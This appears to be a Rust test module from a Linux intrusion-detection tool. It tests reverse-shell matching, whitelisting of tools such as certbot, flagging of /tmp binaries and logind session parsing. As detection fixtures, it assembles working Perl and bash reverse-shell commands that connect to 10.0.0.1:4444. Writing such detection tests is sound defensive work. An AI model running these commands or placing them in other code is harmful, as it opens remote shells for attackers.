        assert!(!kept.details.contains_key("degraded_by_dev_parent"));
    }

    #[test]
    fn test_perl_proximity_required() {
        // perl -e with no socket/connect → no match.
        let benign = "perl -e 'print join(\" \", @ARGV)' a b c";
        assert!(match_reverse_shell(&benign.to_lowercase()).is_none());

        // Real perl reverse shell — fragments avoid literal "exec(" in source.
        let evil = join(&[
            "perl -e 'use Socket; ",
            "socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\")); ",
            "connect(S,sockaddr_in(4444,inet_aton(\"10.0.0.1\"))); ",
            "ex",
            "ec(\"/bin/sh -i\");'",
        ]);
        assert!(match_reverse_shell(&evil.to_lowercase()).is_some());
    }

    #[test]
    fn test_certbot_is_whitelisted() {
        let certbot_cmdlines = [
            "/snap/certbot/5451/bin/python3 -s /snap/certbot/5451/bin/certbot -q renew",
            "python3 /usr/bin/certbot renew --quiet",
            "/usr/bin/python3 /usr/bin/certbot certificates",
        ];

        for cmd in &certbot_cmdlines {
            let cmd_lower = cmd.to_lowercase();
            let is_legitimate = KNOWN_LEGITIMATE_TOOLS
                .iter()
                .any(|tool| cmd_lower.contains(tool));
            assert!(is_legitimate, "Certbot should be whitelisted: {}", cmd);
        }
    }

    #[test]
    fn test_actual_reverse_shell_not_whitelisted() {
        let evil_cmds = [
            "python3 -c 'import socket,subprocess,os'".to_string(),
            join(&["bash -i >& ", "/dev/tcp/", "10.0.0.1/4444 0>&1"]),
            "perl -e 'use Socket;'".to_string(),
        ];

        for cmd in &evil_cmds {
            let cmd_lower = cmd.to_lowercase();
            let is_legitimate = KNOWN_LEGITIMATE_TOOLS
                .iter()
                .any(|tool| cmd_lower.contains(tool));
            assert!(
                !is_legitimate,
                "Actual reverse shell should NOT be whitelisted: {}",
                cmd
            );
        }
    }

    #[test]
    fn test_truncate_string() {
        assert_eq!(truncate_string("hello", 10), "hello");
        assert_eq!(truncate_string("hello world", 5), "hello...");
        assert_eq!(truncate_string("", 5), "");
    }

    #[test]
    fn test_appimage_not_flagged_as_suspicious() {
        let config = ProcessConfig {
            suspicious_dirs: vec!["/tmp".into(), "/dev/shm".into()],
            ..Default::default()
        };
        let module = ProcessModule::new(config);

        let appimage_proc = ProcInfo {
            pid: 1234,
            name: "Viber".to_string(),
            exe: Some("/tmp/.mount_viber.jKGeGh/usr/bin/Viber".to_string()),
            cmdline: vec!["/tmp/.mount_viber.jKGeGh/usr/bin/Viber".to_string()],
            uid: 1000,
            ppid: 0,
            start_time: 0,
        };

        let threats = module.detect_suspicious_binaries(&[appimage_proc]);
        assert!(
            threats.is_empty(),
            "AppImage binary in /tmp/.mount_* should not be flagged"
        );
    }

    #[test]
    fn test_actual_tmp_binary_still_flagged() {
        let config = ProcessConfig {
            suspicious_dirs: vec!["/tmp".into(), "/dev/shm".into()],
            ..Default::default()
        };
        let module = ProcessModule::new(config);

        let malicious_proc = ProcInfo {
            pid: 9999,
            name: "payload".to_string(),
            exe: Some("/tmp/payload".to_string()),
            cmdline: vec!["/tmp/payload".to_string()],
            uid: 1000,
            ppid: 0,
            start_time: 0,
        };

        let threats = module.detect_suspicious_binaries(&[malicious_proc]);
        assert!(
            !threats.is_empty(),
            "Regular /tmp binary should still be flagged"
        );
    }

    #[test]
    fn logind_remote_session_detection() {
        let ssh = "# This is private data. Do not parse.\nUID=1000\nUSER=chris\nREMOTE=1\nSERVICE=sshd\nTYPE=tty\n";
        let local = "UID=1000\nUSER=chris\nREMOTE=0\nTYPE=x11\nSERVICE=gdm-password\n";
        assert!(logind_session_file_is_remote(ssh));
        assert!(!logind_session_file_is_remote(local));
        assert!(!logind_session_file_is_remote(""));
        // Our own process: never panics, returns a bool.
        let _ = pid_in_remote_logind_session(std::process::id());
    }
}

#[cfg(test)]
mod beacon_session_tests {
    use super::*;

    const SEAT: &str = "UID=1000\nUSER=chris\nACTIVE=1\nSTATE=active\nREMOTE=0\nTYPE=x11\nCLASS=user\nSEAT=seat0\nSERVICE=gdm-password\n";

    #[test]
    fn only_the_users_own_seated_local_session_counts() {
        assert!(is_local_seat_session(SEAT, 1000));
        assert!(!is_local_seat_session(SEAT, 1001), "another user's seat");
        let ssh = "UID=1000\nSTATE=active\nREMOTE=1\nREMOTE_HOST=127.0.0.1\nTYPE=tty\nCLASS=user\nSERVICE=sshd\n";
        assert!(!is_local_seat_session(ssh, 1000));
        assert!(!is_local_seat_session(
            &SEAT.replace("SEAT=seat0", "SEAT="),
            1000
        ));
        assert!(!is_local_seat_session(
            &SEAT.replace("CLASS=user", "CLASS=greeter"),
            1000
        ));
        assert!(!is_local_seat_session(
            &SEAT.replace("CLASS=user", "CLASS=background"),
            1000
        ));
        assert!(!is_local_seat_session(
            &SEAT.replace("STATE=active", "STATE=closing"),
            1000
        ));
        assert!(is_local_seat_session(
            &SEAT.replace("STATE=active", "STATE=online"),
            1000
        ));
        // A field name that merely starts with the key does not match.
        assert!(!is_local_seat_session(
            &SEAT.replace("UID=1000", "UIDX=1000"),
            1000
        ));
    }

    #[test]
    fn live_ssh_sessions_are_recognised() {
        let ssh = "UID=1000\nSTATE=active\nREMOTE=1\nSERVICE=sshd\n";
        assert!(is_live_remote_session(ssh, 1000));
        assert!(is_live_remote_session(
            &ssh.replace("active", "online"),
            1000
        ));
        // Logged out but processes left behind (nohup): still remote.
        assert!(is_live_remote_session(
            &ssh.replace("active", "closing"),
            1000
        ));
        assert!(!is_live_remote_session(ssh, 1001));
        assert!(!is_live_remote_session(SEAT, 1000));
    }

    #[test]
    fn desktop_membership_by_audit_session() {
        let seat = SEAT.to_string();
        let ssh = "UID=1000\nSTATE=active\nREMOTE=1\nSERVICE=sshd\n".to_string();
        // Desktop process carrying the user manager's audit session.
        assert!(sid_is_local_desktop(1, 1000, &[seat.clone()], Some(1)));
        // Some other audit session (cron, ssh, another login): no.
        assert!(!sid_is_local_desktop(7, 1000, &[seat.clone()], Some(1)));
        // Not logged in at the seat: no.
        assert!(!sid_is_local_desktop(1, 1000, &[], Some(1)));
        // A live ssh session of the same user turns it off.
        assert!(!sid_is_local_desktop(
            1,
            1000,
            &[seat.clone(), ssh.clone()],
            Some(1)
        ));
        // Someone else's ssh session does not.
        let other = ssh.replace("UID=1000", "UID=1001");
        assert!(sid_is_local_desktop(1, 1000, &[seat, other], Some(1)));
    }

    #[test]
    fn session_scope_from_cgroup() {
        assert_eq!(
            session_scope_id("0::/user.slice/user-1000.slice/session-61.scope\n"),
            Some("61")
        );
        assert_eq!(
            session_scope_id("0::/user.slice/user-1000.slice/session-c2.scope"),
            Some("c2")
        );
        assert_eq!(
            session_scope_id(
                "0::/user.slice/user-1000.slice/user@1000.service/app.slice/app-org.gnome.Terminal.slice/vte-spawn-a.scope"
            ),
            None
        );
        assert_eq!(session_scope_id("0::/system.slice/cron.service"), None);
        assert_eq!(session_scope_id("0::/x/session-../y.scope"), None);
    }

    #[test]
    fn multiplexers_never_vouch() {
        for s in ["tmux: server", "tmux", "screen", "SCREEN"] {
            assert!(is_multiplexer(s), "{s}");
        }
        for s in ["gnome-terminal-", "kitty", "gnome-shell", "konsole"] {
            assert!(!is_multiplexer(s), "{s}");
        }
    }
}
